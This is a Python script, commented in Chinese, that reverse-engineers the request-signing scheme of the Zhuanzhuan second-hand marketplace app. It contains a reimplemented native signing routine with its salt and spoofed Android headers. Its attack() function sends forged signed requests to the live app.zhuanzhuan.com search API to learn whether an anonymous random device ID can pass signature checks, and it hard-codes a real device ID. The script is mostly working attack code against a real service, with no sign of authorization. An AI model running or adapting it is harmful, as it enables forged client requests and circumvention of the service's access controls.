#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""A5-A8: 精确定位通过签名所需的最小凭据集。

已知:
- A1 真id58+tk=真devId        -> PASS
- A2 真id58+tk=随机devId      -> PASS (tk与签名devId一致即可)
- A3 匿名id58 无tk            -> FAIL (-1)
- A4 无cookie                 -> FAIL (-1)
假设: 服务端从 Cookie tk 取 deviceId 复算签名; tk 必须存在且=签名devId。
A5: 匿名id58 + tk=随机devId (自洽)          -> 若PASS: 完全匿名伪造可行!
A6: 仅 tk=随机devId, 无id58                 -> id58是否必需
A7: 匿名id58 + tk=随机 + 真证用不同devId签名 -> tk≠devId 是否拒绝(确认绑定)
"""
import hashlib, json, sys, time, uuid
from urllib.parse import quote_plus, urlencode
import requests, urllib3
urllib3.disable_warnings()

SKIP_PARAM = {"logId","reqUid","logStr","clientIp","version","appType","token",
              "UPLOADED_LOGFILE_KEY","UPLOADED_LOGFILE_NAME","lat","lon",
              "headerMap","cookieMap","realUrl"}

def is_legal(s):
    if s is None or len(s) > 1024 or s in SKIP_PARAM:
        return False
    return all((c.isalnum() or c == '_') for c in s) and len(s) > 0

def get_sort_params(params):
    sb = ""
    for k in sorted(params.keys()):
        if k:
            sb += k + "=" + ("" if params.get(k) is None else str(params[k]))
    return quote_plus(sb, safe="-_.*")

def make_stream(payload, device_id):
    n, m = len(payload), len(device_id)
    return bytes(payload[(2*i) % n] ^ device_id[(2*i+1) % m] for i in range(n))

def native_get_sign(payload, device_id):
    data = payload.encode("utf-8"); did = device_id.encode("utf-8")
    stream = make_stream(data, did)
    return "%032x" % int.from_bytes(hashlib.md5(stream + b"smiletozz").digest(), "big")

def build_sign(headers, body_params, query_params, device_id, zztk=""):
    reqT = str(int(time.time() * 1000))
    m = {}
    for name in headers:
        if name.lower() == "cookie":
            continue
        if is_legal(name) and headers.get(name) is not None:
            m[name] = headers[name]
    m["zztk"] = zztk
    m["zzReqT"] = reqT
    for k, v in body_params.items():
        if is_legal(k) and v is not None and v != "null" and v != "undefined":
            m[k] = v
    for k, v in query_params.items():
        if is_legal(k) and v is not None and v != "null" and v != "undefined":
            m[k] = v
    all_param = "|".join(m.keys())
    sp = get_sort_params(m)
    sign = native_get_sign(sp, device_id) if sp else ""
    return all_param, sign, reqT, sp

def attack(url, body, query, sign_devid, cookie_str, method="POST", name=""):
    headers = {
        "User-Agent": "Dalvik/2.1.0 (Linux; U; Android 12; HONOR SDY-AN00 Build/SKQ1.220521.001)",
        "Accept": "application/json",
        "Accept-Encoding": "gzip",
        "Connection": "keep-alive",
        "Host": "app.zhuanzhuan.com",
        "Content-Type": "application/x-www-form-urlencoded; charset=utf-8",
    }
    all_param, sign, reqT, sp = build_sign(headers, body, query, sign_devid)
    final_url = url + ("?" if query else "") + urlencode(query)
    final_headers = dict(headers)
    if cookie_str:
        final_headers["Cookie"] = cookie_str
    final_headers["zzReqAllParam"] = all_param
    final_headers["zzReqSign"] = sign
    final_headers["zzReqT"] = reqT
    final_headers["zzht"] = "a_15"
    try:
        if method == "POST":
            r = requests.post(final_url, data=body, headers=final_headers, timeout=20, verify=False)
        else:
            r = requests.get(final_url, headers=final_headers, timeout=20, verify=False)
        try:
            j = r.json()
            rc = j.get("respCode", j.get("code", j.get("errno", "?")))
            preview = json.dumps(j, ensure_ascii=False)[:250]
            verdict = f"PASS(rc={rc})" if str(rc) in ("0","200","0000") else f"CODE={rc}"
        except Exception:
            verdict = f"HTTP{r.status_code} non-json"; preview = r.text[:200]
        print(f"[{verdict}] {name}")
        print(f"    cookie: {cookie_str[:70] if cookie_str else '(none)'}")
        print(f"    sign_devId: {sign_devid}")
        print(f"    resp: {preview}")
    except Exception as e:
        print(f"[ERR] {name}: {e}")
    print()

if __name__ == "__main__":
    s = requests.Session()
    rr = s.get("https://app.zhuanzhuan.com/api/getsearchword",
               headers={"User-Agent": "Dalvik/2.1.0 (Linux; U; Android 12; HONOR SDY-AN00)"},
               timeout=15, verify=False)
    anon_id58 = s.cookies.get("id58", "")
    print("anon id58:", anon_id58)

    rand_dev = uuid.uuid4().hex.upper()[:32]
    REAL_DEV = "418ED8FB2AA91B81CF03719079BEB69C"
    body = {"keyword": "iphone 13", "pagesize": "20", "usePgParam": "1",
            "requestmark": str(int(time.time()*1000)),
            "sessionStr": '{"pageName":"search","page":1}',
            "search_9_0_0": "B", "searchAccurateFilterAB": "2", "recModelAB": "1",
            "changeIntention": "0", "b2cInfoCardAB": "A", "searchStandardPropertiesAB": "1",
            "searchWord": "iphone 13"}
    url = "https://app.zhuanzhuan.com/zz/transfer/search"

    # A5: 匿名id58 + tk=随机devId (tk 与签名一致)  -> 关键测试
    attack(url, body, {}, rand_dev,
           f"id58={anon_id58}; tk={rand_dev}",
           name="A5 anon id58 + tk=randDevId (self-consistent)")
    # A6: 仅 tk=随机devId, 无 id58
    attack(url, body, {}, rand_dev,
           f"tk={rand_dev}",
           name="A6 only tk=randDevId, no id58")
    # A7: 匿名id58 + tk=随机A, 但用随机B签名 -> 验证 tk≠devId 是否拒绝
    attack(url, body, {}, uuid.uuid4().hex.upper()[:32],
           f"id58={anon_id58}; tk={rand_dev}",
           name="A7 anon id58 + tk=A but sign with B (must FAIL if bound)")
    # A8: 匿名id58 + tk=真devId, 用真devId签名 (App真tk, 匿名id58)
    attack(url, body, {}, REAL_DEV,
           f"id58={anon_id58}; tk={REAL_DEV}",
           name="A8 anon id58 + tk=REAL devId")